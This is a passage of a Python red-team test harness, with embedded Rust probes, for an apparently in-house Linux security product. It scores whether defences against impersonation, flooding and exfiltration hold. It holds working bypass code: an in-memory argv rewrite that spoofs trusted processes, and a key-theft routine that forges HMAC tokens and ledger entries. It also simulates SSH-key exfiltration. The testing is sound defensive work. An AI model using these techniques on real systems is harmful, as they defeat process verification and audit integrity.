        let dst = Ipv4Addr::new(203, 0, 113, 88);
        let mut max_loss_lvl: Option<Level> = None;
        for k in 0..200u64 {
            let mut s = mk_sample(1000, 401, 4001, 9401, ex_t + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false);
            s.taint_flags = hearth_abi::WALL_USER_IMAGE;
            w40.sample(&s);
            if let Some(l) = drain_max_level(&mut w40) {
                max_loss_lvl = Some(max_loss_lvl.map_or(l, |c| c.max(l)));
            }
        }
        let exfil_under_loss = format!("{:?}", max_loss_lvl);
        println!(
            "RT_RUST:RT-1D-02:{{\"loss_3_equal\":{},\"loss_40_rot\":{},\"exfil_under_loss\":\"{}\"}}",
            loss_3_equal, loss_40_rot, exfil_under_loss
        );

        let mut w1 = Engine::new(Mode::Autonomous);
        for k in 0..48u64 {
            w1.flood.observe(1000, 0xBAD1, ts0 + k * 1000);
        }
        for k in 0..12u64 {
            w1.flood.observe(1000, 0x600D, ts0 + k * 1000);
        }
        w1.telemetry_flood_attributed(1000, 0, ts0 + 100_000);
        let flooder_throttled = w1.flood_throttled(1000, 0xBAD1, ts0 + 200_000);
        let benign_throttled = w1.flood_throttled(1000, 0x600D, ts0 + 200_000);
        let global_loss = w1.loss;
        println!(
            "RT_RUST:RT-1D-06:{{\"flooder_throttled\":{},\"benign_throttled\":{},\"global_loss\":{}}}",
            flooder_throttled, benign_throttled, global_loss
        );
    }

    #[test]
    fn rt_1d_04_covert_protocol_zero_dropped_by_wall() {
        let mut w = Engine::new(Mode::Autonomous);
        let ts0 = 50 * SECOND;
        let ex = mk_event(1000, 501, 5001, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0);
        w.event(&ex);
        w.event(&mk_event(1000, 501, 5001, Kind::Open, Class::Credential, ts0 + SECOND, [0; 4], 0, 0));
        let mut covert = mk_event(1000, 501, 5001, Kind::Connect, Class::Udp, ts0 + 2 * SECOND, [169, 254, 169, 254], 80, 0);
        let decoded_ok = covert.protocol == 0;
        covert.taint_flags = DOWNLOAD;
        w.event(&covert);
        let decision_emitted = w.pop().is_some();
        println!(
            "RT_RUST:RT-1D-04:{{\"abi_decoded_proto0\":{},\"wall_decision_emitted\":{}}}",
            decoded_ok, decision_emitted
        );
    }
}
'''

RUST_MIRAGE_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod rt_law4_mirage_probes {
    use super::*;
    use std::net::{IpAddr, Ipv4Addr};

    #[test]
    fn rt_1a_03_mirage_rust_window_check() {
        let eng = MirageEngine::new(SipKey::new(0x1111_2222_3333_4444, 0x5555_6666_7777_8888), PowerProfile::AcPower);
        let mut windows = Vec::new();
        let mut persona_wins = Vec::new();
        for p in 0..6u8 {
            let src = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10 + p));
            let dst = IpAddr::V4(Ipv4Addr::new(192, 0, 2, 1));
            let reply = eng.build_synack(src, dst, 40000 + p as u16, 443, 74, 120 * hearth_abi::SECOND).expect("reply");
            windows.push(reply.window);
            persona_wins.push(reply.persona.init_window);
        }
        println!(
            "RT_RUST:RT-1A-03:{{\"reply_windows\":{:?},\"persona_init_windows\":{:?}}}",
            windows, persona_wins
        );
    }
}
'''

RUST_SERVICE_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod rt_law4_service_probes {
    use super::*;

    #[test]
    fn rt_1a_01_alerts_peer_impersonation_bypasses() {
        let bypass_desktop = defenses::is_verified_alerts_exe(
            "/usr/bin/python3",
            b"/usr/bin/python3\0/home/bob/.local/share/hearthav-desktop/hearthav\0",
            1000,
        );
        let bypass_no_isolated = defenses::is_verified_alerts_exe(
            "/usr/bin/python3",
            b"/usr/bin/python3\0/usr/lib/hearthav/hearthav\0",
            1000,
        );
        let bypass_nul_pad = defenses::is_verified_alerts_exe(
            "/usr/bin/python3",
            b"/usr/bin/python3\0/usr/lib/hearthav/monitor.py\0\0\0\0",
            1000,
        );
        println!(
            "RT_RUST:RT-1A-01:{{\"bypass_desktop\":{},\"bypass_no_isolated\":{},\"bypass_nul_pad\":{}}}",
            bypass_desktop, bypass_no_isolated, bypass_nul_pad
        );
    }

    #[test]
    fn rt_1c_06_fusion_8_cue_kinds_and_wall_scrutiny() {
        use hearth_fusion::mesh::CueKind;
        let all_kinds = [
            CueKind::MemInspect,
            CueKind::ProbeScan,
            CueKind::ImmunePreShadow,
            CueKind::DeceptionArmLure,
            CueKind::WallEgressScrutiny,
            CueKind::WallEgressHold,
            CueKind::WallWatchIoc,
            CueKind::FreezeLearners,
        ];
        let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
        let ts = 10 * hearth_abi::SECOND;
        w.apply_mesh_scrutiny(1000, 42, 0xABCD, ts);
        w.apply_mesh_egress_hold(1000, 42, 0xABCD, ts);
        w.apply_mesh_watch_ioc(0x9999, ts);
        let watch_ok = w.has_watch_ioc(0x9999, ts + 1);
        println!(
            "RT_RUST:RT-1C-06:{{\"cue_kind_count\":{},\"watch_ok\":{}}}",
            all_kinds.len(), watch_ok
        );
    }
}
'''

RUST_HEARTHD_WALL_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod rt_law4_hearthd_wall_probes {
    use super::*;

    #[test]
    fn rt_1d_01_uid_60513_responses_plan_drop() {
        let uid = 60513u32;
        let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
        let ts = 10 * hearth_abi::SECOND;
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&33u64.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&55u64.to_le_bytes());
        b[48..52].copy_from_slice(&66u32.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = hearth_abi::Kind::Exec as u8;
        b[64] = hearth_abi::Class::MemfdExec as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..77].copy_from_slice(b"memfd");
        let ex = hearth_abi::Event::parse(&b).expect("uid 60513 event decodes");
        w.event(&ex);
        let s = hearth_abi::WallSample {
            ts: ts + hearth_abi::SECOND,
            pid: 66,
            uid,
            start: 33,
            cgroup: 4,
            cookie: 888,
            lineage: 33 ^ (66u64 << 32),
            dev: 7,
            ino: 55,
            generation: 0,
            taint_flags: hearth_abi::MEMFD,
            zone_id: 0,
            remote: std::net::IpAddr::V4(std::net::Ipv4Addr::new(169, 254, 169, 254)),
            local: std::net::IpAddr::V4(std::net::Ipv4Addr::new(10, 0, 0, 5)),
            port: 80,
            local_port: 50001,
            protocol: 6,
            seq: 0,
            ingress: false,
            tcp_flags: 2,
            payload_len: 0,
            payload: Vec::new(),
        };
        w.sample(&s);
        let dec = w.pop().expect("hearth-wall emits Sever for uid 60513");
        let wall_level = format!("{:?}", dec.level);
        let resp = responses::Responses::default();
        let plan_some = resp
            .plan(&dec, WallMode::Autonomous, ts + hearth_abi::SECOND, std::time::Duration::from_secs(10))
            .is_some();
        println!(
            "RT_RUST:RT-1D-01:{{\"abi_accepted\":true,\"wall_level\":\"{}\",\"responses_plan_some\":{}}}",
            wall_level, plan_some
        );
    }
}
'''


def run_docker_rust_probes(xdp_c11: dict[str, Any]) -> dict[str, dict[str, Any]]:
    _add_hearth_paths()
    import guard

    uid = os.getuid()
    gid = os.getgid()
    cargo_src = Path.home() / ".cargo"
    with tempfile.TemporaryDirectory(prefix="rt_rust_snippets_") as td:
        td_path = Path(td)
        (td_path / "wall_probes.rs").write_text(RUST_WALL_PROBES, encoding="utf-8")
        (td_path / "mirage_probes.rs").write_text(RUST_MIRAGE_PROBES, encoding="utf-8")
        (td_path / "service_probes.rs").write_text(RUST_SERVICE_PROBES, encoding="utf-8")
        (td_path / "hearthd_wall_probes.rs").write_text(RUST_HEARTHD_WALL_PROBES, encoding="utf-8")

        script = (
            "set -e; "
            "rm -rf /tmp/rt_work && mkdir -p /tmp/rt_work; "
            "ln -s /repo/HearthAV/confinement /tmp/rt_work/confinement; "
            "cp -a /repo/HearthAV/core /tmp/rt_work/core; "
            "cat /snippets/wall_probes.rs >> /tmp/rt_work/core/crates/hearth-wall/src/lib.rs; "
            "cat /snippets/mirage_probes.rs >> /tmp/rt_work/core/crates/hearth-wall/src/inbound/mirage.rs; "
            "cat /snippets/service_probes.rs >> /tmp/rt_work/core/bins/hearthd/src/service.rs; "
            "cat /snippets/hearthd_wall_probes.rs >> /tmp/rt_work/core/bins/hearthd/src/wall.rs; "
            "cd /tmp/rt_work/core; "
            "cargo test --offline --locked -p hearth-wall --lib rt_law4_ -- --nocapture; "
            "cargo test --offline --locked -p hearthd --features live --bin hearthd rt_law4_ -- --nocapture"
        )
        cmd = [
            "docker", "run", "--rm", "--network", "none",
            "-u", f"{uid}:{gid}",
            "-v", f"{REPO_ROOT}:/repo:ro",
            "-v", f"{td_path}:/snippets:ro",
            "-v", f"{cargo_src}:/opt/cargo_ro:ro",
            "-e", "CARGO_HOME=/opt/cargo_ro",
            "-e", "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "sh", "-c", script,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=420)
        if proc.returncode != 0:
            raise RuntimeError(f"Docker Rust probe failed (rc={proc.returncode}):\n{proc.stdout[-2500:]}\n{proc.stderr[-2500:]}")

    parsed: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if line.startswith("RT_RUST:"):
            _, pid, payload_json = line.split(":", 2)
            parsed[pid] = json.loads(payload_json)

    out: dict[str, dict[str, Any]] = {}

    # RT-1A-01
    r_1a01 = parsed["RT-1A-01"]
    svc_src = (HEARTH_ROOT / "core/bins/hearthd/src/service.rs").read_text(encoding="utf-8")
    apps_unverified = "if let Some(peer) = d.apps.accept(uid)?" in svc_src and "is_verified_alerts_peer" not in svc_src[svc_src.index("d.apps.accept(uid)?"):svc_src.index("d.apps.accept(uid)?") + 220]
    defended_1a01 = (not r_1a01["bypass_desktop"]) and (not r_1a01["bypass_no_isolated"]) and (not r_1a01["bypass_nul_pad"]) and (not apps_unverified)
    out["RT-1A-01"] = {
        "defended": defended_1a01,
        "passed": defended_1a01,
        "root_cause_id": None if defended_1a01 else "RC-01",
        "evidence": (
            f"Compiled hearthd::defenses::is_verified_alerts_exe: user-writable desktop script bypass={r_1a01['bypass_desktop']}, "
            f"non-isolated python3 (PYTHONPATH hijack) bypass={r_1a01['bypass_no_isolated']}, "
            f"NUL-padded argv rewrite bypass={r_1a01['bypass_nul_pad']}; service.rs:1166 apps socket lacks peer exe check={apps_unverified}."
        ),
    }

    # RT-1A-03 (combines Rust MirageEngine::build_synack + C11 wall_xdp.bpf.c)
    r_1a03 = parsed["RT-1A-03"]
    all_win_16 = all(w == 16 for w in r_1a03["reply_windows"])
    zwp_expands = xdp_c11["zwp_w0"] > 16  # 16 -> 64 -> 16 -> 0
    defended_1a03 = (
        (not all_win_16)
        and (not zwp_expands)
        and (not xdp_c11["unsolicited_tsopt"])
        and (not xdp_c11["phantom_ack_bug"])
        and (not xdp_c11["rst_ack_zwp_bug"])
        and bool(xdp_c11["csum_ok"])
        and bool(xdp_c11["anti_amp_ok"])
    )
    out["RT-1A-03"] = {
        "defended": defended_1a03,
        "passed": defended_1a03,
        "root_cause_id": None if defended_1a03 else "RC-02",
        "evidence": (
            f"Compiled MirageEngine::build_synack() returned window={r_1a03['reply_windows']} despite persona init_window={r_1a03['persona_init_windows']}; "
            f"live wall_xdp.bpf.c hw_mirage_zwp_window(*, 16) expands 16->{xdp_c11['zwp_w0']}->{xdp_c11['zwp_w1']}->{xdp_c11['zwp_w2']}; "
            f"unsolicited TSopt on SYN without TSopt={bool(xdp_c11['unsolicited_tsopt'])}; phantom reply_ack=seq+1 on 0B ACK={xdp_c11['phantom_ack_bug']}; "
            f"ZWP reply to RST|ACK/FIN|ACK={xdp_c11['rst_ack_zwp_bug']}; (IPv4/IPv6 checksums valid={bool(xdp_c11['csum_ok'])}, anti-amp={bool(xdp_c11['anti_amp_ok'])})."
        ),
    }

    # RT-1C-02
    r_1c02 = parsed["RT-1C-02"]
    evicted = r_1c02["before_evict"] and (not r_1c02["after_evict"])
    wall_lib_src = (HEARTH_ROOT / "core/crates/hearth-wall/src/lib.rs").read_text(encoding="utf-8")
    watch_ioc_reads = len(re.findall(r"watch_iocs", wall_lib_src))
    event_body = wall_lib_src[wall_lib_src.index("pub fn event("):wall_lib_src.index("pub fn expire(")]
    sample_body = wall_lib_src[wall_lib_src.index("pub fn sample("):wall_lib_src.index("pub fn hints(")]
    watch_ioc_dead = r_1c02["has_ioc"] and (not r_1c02["ioc_decision"]) and ("watch_iocs" not in event_body) and ("watch_iocs" not in sample_body)
    defended_1c02 = (not watch_ioc_dead) and (not evicted)
    out["RT-1C-02"] = {
        "defended": defended_1c02,
        "passed": defended_1c02,
        "root_cause_id": None if defended_1c02 else "RC-06",
        "evidence": (
            f"Compiled hearth-wall::Engine: apply_mesh_watch_ioc stored={r_1c02['has_ioc']} but watch_iocs never read in event()/sample() (refs={watch_ioc_reads}, dead_end={watch_ioc_dead}); "
            f"64 decoy cues evicted active WallEgressHold (before={r_1c02['before_evict']}, after={r_1c02['after_evict']})."
        ),
    }

    # RT-1C-03
    r_1c03 = parsed["RT-1C-03"]
    exfil_blocked = any(lvl in r_1c03["dev_exfil_level"] for lvl in ("Throttle", "Sever", "Freeze"))
    flood_blocked = any(lvl in r_1c03["dev_flood_level"] for lvl in ("Throttle", "Sever", "Freeze"))
    defended_1c03 = exfil_blocked and flood_blocked
    out["RT-1C-03"] = {
        "defended": defended_1c03,
        "passed": defended_1c03,
        "root_cause_id": None if defended_1c03 else "RC-06",
        "evidence": (
            f"Compiled hearth-wall::Engine Autonomous: verified /usr/bin/python3 (Role::Developer) reading ~/.ssh/id_rsa + 12.8MiB HTTPS:443 exfil -> {r_1c03['dev_exfil_level']} (bypass!); "
            f"same lineage under active record_saturation() FLOOD_BACKPRESSURE -> {r_1c03['dev_flood_level']} (immune!)."
        ),
    }

    # RT-1C-04 (adversarial check — defended!)
    r_1c04 = parsed["RT-1C-04"]
    defended_1c04 = "Sever" in r_1c04["unk_exfil_level"]
    out["RT-1C-04"] = {
        "defended": defended_1c04,
        "passed": defended_1c04,
        "root_cause_id": None,
        "evidence": f"Compiled hearth-wall::Engine Autonomous: unverified non-MEMFD /tmp/rt_dropper_bin reading ~/.ssh/id_rsa + asymmetric HTTPS exfil -> {r_1c04['unk_exfil_level']} (defended).",
    }

    # RT-1C-05 (benign twin)
    r_1c05 = parsed["RT-1C-05"]
    passed_1c05 = r_1c05["fp_enforcements"] == 0
    out["RT-1C-05"] = {
        "defended": passed_1c05,
        "passed": passed_1c05,
        "root_cause_id": None,
        "evidence": f"Compiled hearth-wall::Engine Autonomous: Firefox/ssh/openvpn/cargo benign sessions -> fp_enforcements={r_1c05['fp_enforcements']}.",
    }

    # RT-1C-06 (benign twin)
    r_1c06 = parsed["RT-1C-06"]
    passed_1c06 = r_1c06["cue_kind_count"] == 8 and r_1c06["watch_ok"]
    out["RT-1C-06"] = {
        "defended": passed_1c06,
        "passed": passed_1c06,
        "root_cause_id": None,
        "evidence": f"Compiled hearth_fusion::mesh::CueKind exposes all {r_1c06['cue_kind_count']} cue variants; hearth-wall scrutiny/hold/watch_ioc tables accept Rust-internal cues (watch_ok={r_1c06['watch_ok']}).",
    }

    # RT-1D-01
    r_1d01 = parsed["RT-1D-01"]
    guard_accepts_60513 = bool(guard.CORE_UID.fullmatch("60513"))
    # Count stale 60000/59999 UID gates across enforcement/control files
    stale_targets = [
        ("HearthAV/core/bpf/sock_kill.bpf.c", "60000"),
        ("HearthAV/core/bins/hearthd/src/wall/responses.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-bpf/src/live/wall.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-bpf/src/live/wall_actor.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-bpf/src/live/handover.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-bpf/src/apps.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-netlink/src/apps.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-contain/src/job.rs", "1000..60000"),
        ("HearthAV/core/crates/hearth-fusion/src/checkpoint.rs", "59999"),
        ("HearthAV/core/crates/hearth-fusion/src/journal.rs", "59999"),
        ("HearthAV/core/bins/hearthd/src/gate.rs", "1000..60000"),
        ("HearthAV/core/bins/hearthd/src/gate/scope.rs", "1000..60000"),
        ("HearthAV/core/bins/hearthd/src/gate/watch.rs", "1000..60000"),
        ("HearthAV/core/bins/hearthd/src/zones.rs", "1000..60000"),
        ("HearthAV/core/bins/hearth-ctl/src/defenses.rs", "1000..60000"),
        ("HearthAV/core/bins/hearth-ctl/src/main.rs", "1000..60000"),
        ("HearthAV/src/audit_policy/guard.py", "[1-5][0-9]{4}"),
        ("HearthAV/src/setup/setup_core.py", "60000"),
        ("HearthAV/src/unified_core/correlation.py", "59999"),
        ("HearthAV/confinement/lsm/config.c", "60000"),
        ("HearthAV/confinement/sensor/sensor.c", "60000"),
    ]
    stale_hits = [rel for rel, pat in stale_targets if pat in (REPO_ROOT / rel).read_text(encoding="utf-8")]
    defended_1d01 = r_1d01["responses_plan_some"] and guard_accepts_60513 and len(stale_hits) == 0
    out["RT-1D-01"] = {
        "defended": defended_1d01,
        "passed": defended_1d01,
        "root_cause_id": None if defended_1d01 else "RC-07",
        "evidence": (
            f"Compiled Rust UID 60513 (systemd-homed): hearth-abi Event::parse=True, hearth-wall Engine={r_1d01['wall_level']}, "
            f"YET hearthd::wall::responses::Responses::plan() returned None (plan_some={r_1d01['responses_plan_some']}); "
            f"guard.CORE_UID accepts 60513={guard_accepts_60513}; {len(stale_hits)} downstream files still hardcode 1000..60000."
        ),
    }

    # RT-1D-02
    r_1d02 = parsed["RT-1D-02"]
    defended_1d02 = (not r_1d02["loss_3_equal"]) and (not r_1d02["loss_40_rot"]) and ("Sever" in r_1d02["exfil_under_loss"])
    out["RT-1D-02"] = {
        "defended": defended_1d02,
        "passed": defended_1d02,
        "root_cause_id": None if defended_1d02 else "RC-08",
        "evidence": (
            f"Compiled hearth-wall::Engine + FloodAttributor: 3 equal lineages (33.3% each) -> global self.loss={r_1d02['loss_3_equal']}; "
            f"40 rotating lineages (>32 slots) -> global self.loss={r_1d02['loss_40_rot']}; "
            f"concurrent unverified non-MEMFD credential exfil under induced loss downgraded to {r_1d02['exfil_under_loss']} (not Sever!)."
        ),
    }

    # RT-1D-04
    r_1d04 = parsed["RT-1D-04"]
    self_bpf = (HEARTH_ROOT / "core/bpf/self.bpf.c").read_text(encoding="utf-8")
    sensor_bpf = (HEARTH_ROOT / "core/bpf/sensor.bpf.c").read_text(encoding="utf-8")
    missing_bpf_cmds = [c for c in ("BPF_MAP_GET_FD_BY_ID", "BPF_LINK_UPDATE", "BPF_PROG_ATTACH", "BPF_OBJ_GET", "BPF_PROG_TYPE_SYSCALL") if c not in self_bpf]
    missing_af = [af for af in ("AF_PACKET", "AF_XDP", "AF_VSOCK") if af not in sensor_bpf]
    defended_1d04 = (not missing_bpf_cmds) and (not missing_af) and r_1d04["wall_decision_emitted"]
    out["RT-1D-04"] = {
        "defended": defended_1d04,
        "passed": defended_1d04,
        "root_cause_id": None if defended_1d04 else "RC-09",
        "evidence": (
            f"self.bpf.c missing guards: {missing_bpf_cmds}; sensor.bpf.c missing address families: {missing_af}; "
            f"compiled hearth-wall::Engine: hearth-abi decoded covert protocol==0 ({r_1d04['abi_decoded_proto0']}), "
            f"but hearth-wall/src/lib.rs:457 dropped it (wall_decision_emitted={r_1d04['wall_decision_emitted']})."
        ),
    }

    # RT-1D-06 (adversarial check — defended!)
    r_1d06 = parsed["RT-1D-06"]
    defended_1d06 = r_1d06["flooder_throttled"] and (not r_1d06["benign_throttled"]) and (not r_1d06["global_loss"])
    out["RT-1D-06"] = {
        "defended": defended_1d06,
        "passed": defended_1d06,
        "root_cause_id": None,
        "evidence": (
            f"Compiled hearth-wall::Engine: single dominant flooder (48 vs 12) -> flooder_throttled={r_1d06['flooder_throttled']}, "
            f"benign_throttled={r_1d06['benign_throttled']}, global_loss={r_1d06['global_loss']} (defended)."
        ),
    }

    return out


# ---------------------------------------------------------------------------
# Modality 4: Air-Gapped Linux 6.8 KVM Worker Probes
# ---------------------------------------------------------------------------
def _spawn_argv_spoof_script(target_script: str, sock_path: str, mode: str) -> str:
    """Benign in-memory argv rewrite test helper for KVM SO_PEERCRED verification."""
    return f"""
import ctypes, os, socket, sys, time
stat_raw = open('/proc/self/stat', 'rb').read()
rp = stat_raw.rfind(b')')
fields = stat_raw[rp+2:].split()
arg_start = int(fields[45])
arg_end = int(fields[46])
size = arg_end - arg_start
prefix = b'/usr/bin/python3\\x00' + {target_script!r}.encode() + b'\\x00'
if {mode!r} == 'self_id':
    prefix = b'/usr/bin/python3\\x00-I\\x00' + {target_script!r}.encode() + b'\\x00scan\\x00'
rem = size - len(prefix)
assert rem >= 2, f'arg buffer too small: {{size}} vs {{len(prefix)}}'
buf = prefix + b'X' * (rem - 1) + b'\\x00'
assert len(buf) == size
arr = (ctypes.c_char * size).from_address(arg_start)
arr[:] = buf
if {mode!r} == 'immune_sock':
    s = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET)
    s.settimeout(3.0)
    s.connect({sock_path!r})
    s.send(b'{{"cmd":"ping"}}')
    resp = s.recv(4096)
    print('RESP:' + resp.decode('utf-8', 'replace'), flush=True)
    s.close()
else:
    print('READY:' + str(os.getpid()), flush=True)
    time.sleep(2.5)
"""


def run_kvm_worker() -> dict[str, dict[str, Any]]:
    _add_hearth_paths()
    out: dict[str, dict[str, Any]] = {}

    # RT-1A-05: keyed_token_u64 per-process random _BOOT_SALT isolation
    py_code = (
        f"import sys; sys.path.insert(0, '{HEARTH_ROOT}/src/monitoring'); "
        f"sys.path.insert(0, '{HEARTH_ROOT}/src/audit_policy'); "
        "import hearth_mesh; print(hearth_mesh.keyed_token_u64('rt_probe', 'canary.example'))"
    )
    t1 = int(subprocess.check_output([sys.executable, "-c", py_code], text=True).strip())
    t2 = int(subprocess.check_output([sys.executable, "-c", py_code], text=True).strip())
    other_callers = []
    for p in (HEARTH_ROOT / "src").rglob("*.py"):
        if p.name != "hearth_mesh.py" and "keyed_token_u64" in p.read_text(encoding="utf-8", errors="ignore"):
            other_callers.append(p.name)
    defended_1a05 = (t1 != t2) and (t1 > 0) and (t2 > 0) and (len(other_callers) == 0)
    out["RT-1A-05"] = {
        "defended": defended_1a05,
        "passed": defended_1a05,
        "root_cause_id": None,
        "evidence": f"KVM Linux 6.8 two processes: token1={t1}, token2={t2} (distinct={t1 != t2}); cross-process callers={other_callers}.",
    }

    # RT-1A-06 (Benign Twin): DecoyPredicateServer verified query + unverified rejection + >64 batch
    import deception_decoys as dd
    alarms: list[tuple[int, str]] = []
    with tempfile.TemporaryDirectory(prefix="rt_1a06_") as td:
        srv = dd.DecoyPredicateServer(
            Path(td),
            managed_inodes={(2049, 88101): 12345},
            on_unauthorized=lambda pid, why: alarms.append((pid, why)),
        )
        r_ver = srv.handle_request({"cmd": "check", "entries": [[2049, 88101], [2049, 99999]]}, peer_verified=True, peer_pid=1001)
        r_unv = srv.handle_request({"cmd": "check", "entries": [[2049, 88101]]}, peer_verified=False, peer_pid=2002)
        r_big = srv.handle_request({"cmd": "check", "entries": [[2049, i] for i in range(65)]}, peer_verified=True, peer_pid=1001)
    passed_1a06 = (
        r_ver.get("ok") is True and r_ver.get("matches") == [True, False]
        and r_unv.get("ok") is False and r_unv.get("alarm_meta_recon") is True and len(alarms) == 1
        and r_big.get("ok") is False
    )
    out["RT-1A-06"] = {
        "defended": passed_1a06,
        "passed": passed_1a06,
        "root_cause_id": None,
        "evidence": f"KVM DecoyPredicateServer: verified={r_ver}, unverified={r_unv} (alarms={len(alarms)}), batch65={r_big}.",
    }

    # RT-1A-07 (Benign Twin): self_identity.is_hearthav_process rejects live python3 -c argv spoof via cgroup check
    import self_identity as si
    spoof_code = _spawn_argv_spoof_script(str(HEARTH_ROOT / "hearthav"), "", "self_id")
    proc_sp = subprocess.Popen(
        ["/usr/bin/python3", "-c", spoof_code, "P" * 160],
        stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
    )
    try:
        line = proc_sp.stdout.readline().strip() if proc_sp.stdout else ""
        sp_pid = int(line.split(":", 1)[1])
        raw_cmd = Path(f"/proc/{sp_pid}/cmdline").read_bytes()
        parsed_ok = si._parse_raw_cmdline(raw_cmd) is not None
        accepted_by_si = si.is_hearthav_process(sp_pid)
    finally:
        proc_sp.terminate()
        proc_sp.wait(timeout=5)
    passed_1a07 = parsed_ok and (not accepted_by_si)
    out["RT-1A-07"] = {
        "defended": passed_1a07,
        "passed": passed_1a07,
        "root_cause_id": None,
        "evidence": f"KVM live python3 -c exact-length argv rewrite (pid={sp_pid}): _parse_raw_cmdline_parsed={parsed_ok}, self_identity.is_hearthav_process={accepted_by_si} (properly rejected via cgroup check!).",
    }

    # RT-1B-01: Live KVM python3 -c in-place argv overwrite bypasses ImmuneControlServer SO_PEERCRED
    import hearth_immune_ipc as hipc
    peer_verified_result: list[bool] = []
    with tempfile.TemporaryDirectory(prefix="rt_1b01_") as td:
        sock_path = Path(td) / hipc.CONTROL_SOCK_NAME
        srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
        srv.bind(str(sock_path))
        os.chmod(sock_path, 0o600)
        srv.listen(4)
        srv.settimeout(5.0)

        def _accept_once() -> None:
            try:
                conn, _ = srv.accept()
                try:
                    ok = hipc.is_verified_control_peer(conn)
                    peer_verified_result.append(ok)
                    _ = conn.recv(4096)
                    conn.send(json.dumps({"peer_verified": ok}).encode())
                finally:
                    conn.close()
            finally:
                srv.close()

        th = threading.Thread(target=_accept_once, daemon=True)
        th.start()
        spoof_code_1b = _spawn_argv_spoof_script(str(HEARTH_ROOT / "src/immune/hearth_immune.py"), str(sock_path), "immune_sock")
        cp = subprocess.run(
            ["/usr/bin/python3", "-c", spoof_code_1b, "P" * 180],
            capture_output=True, text=True, timeout=10,
        )
        th.join(timeout=5)
    bypassed_1b01 = bool(peer_verified_result) and (peer_verified_result[0] is True)
    defended_1b01 = not bypassed_1b01
    out["RT-1B-01"] = {
        "defended": defended_1b01,
        "passed": defended_1b01,
        "root_cause_id": None if defended_1b01 else "RC-04",
        "evidence": (
            f"KVM live AF_UNIX SEQPACKET: unprivileged /usr/bin/python3 -c with in-place argv rewrite -> "
            f"is_verified_control_peer(conn)={peer_verified_result}; child_out={cp.stdout.strip()} (rc={cp.returncode})."
        ),
    }

    # RT-1B-02: Same-UID immune.key read + HMAC mint AND unauthenticated ledger.db + thaw.gen sync bypass
    import hearth_immune as hi
    with tempfile.TemporaryDirectory(prefix="rt_1b02_") as td:
        st_dir = Path(td) / "immune_state"
        st_dir.mkdir(parents=True, mode=0o700)
        key_bytes_init = hi._load_or_create_immune_key(st_dir, create=True)
        assert key_bytes_init is not None
        eng = hi.ImmuneEngine(state_dir=st_dir, home_root=Path(td), sys_root=Path(td) / "sys", protected_roots=())
        # Spawn a benign sleeper child so thaw_pids_cross_process has a real target PID
        sleeper = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng.ml_sentinel.freeze_calibration()
            eng._incident_lineage["inc-rt-1b-02"] = "lin-rt-1b-02"
            eng.ledger.add(
                "immune_frozen", "immune",
                incident_id="inc-rt-1b-02", lineage_id="lin-rt-1b-02", pids=[sleeper.pid],
            )

            # Attack A: Same-UID process reads 0600 immune.key and mints valid HMAC thaw token
            key_file = st_dir / "immune.key"
            key_mode = oct(key_file.lstat().st_mode & 0o777)
            stolen_key = key_file.read_bytes()
            forged_valid_tok = hipc.mint_thaw_token(stolen_key, "inc-rt-1b-02", True, ttl_seconds=300)
            mint_bypass_ok = bool(eng.thaw_incident("inc-rt-1b-02", mark_false_positive=True, auth_token=forged_valid_tok, require_auth=True))

            # Attack B: Fresh incident — NO immune.key, NO immune.sock! Write unkeyed SHA-256-chained row to ledger.db + bump thaw.gen
            eng.ml_sentinel.freeze_calibration()
            eng._incident_lineage["inc-rt-1b-02b"] = "lin-rt-1b-02b"
            eng.ledger.add(
                "immune_frozen", "immune",
                incident_id="inc-rt-1b-02b", lineage_id="lin-rt-1b-02b", pids=[sleeper.pid],
            )
            db_path = st_dir / "ledger.db"
            con = sqlite3.connect(str(db_path))
            try:
                row = con.execute("SELECT seq, hash FROM ledger_entries ORDER BY seq DESC LIMIT 1").fetchone()
                prev_seq, prev_hash = int(row[0]), str(row[1])
                next_seq = prev_seq + 1
                at_now = int(time.time())
                body_str = hipc.canonical_json({
                    "incident_id": "inc-rt-1b-02b",
                    "lineage_id": "lin-rt-1b-02b",
                    "mark_false_positive": True,
                })
                chain_in = hipc.canonical_json([next_seq, at_now, "immune_thawed", "user", body_str, prev_hash]).encode("ascii")
                new_hash = hashlib.sha256(chain_in).hexdigest()
                con.execute(
                    "INSERT INTO ledger_entries(seq, at, action, actor, body, previous, hash) VALUES (?, ?, ?, ?, ?, ?, ?)",
                    (next_seq, at_now, "immune_thawed", "user", body_str, prev_hash, new_hash),
                )
                con.execute("UPDATE ledger_meta SET seq = ?, head = ? WHERE id = 1", (next_seq, new_hash))
                con.commit()
            finally:
                con.close()
            hipc.bump_thaw_gen(eng.core, st_dir, "inc-rt-1b-02b")
            synced = eng.sync_external_control()
            ml_unfrozen = not eng.ml_sentinel._frozen
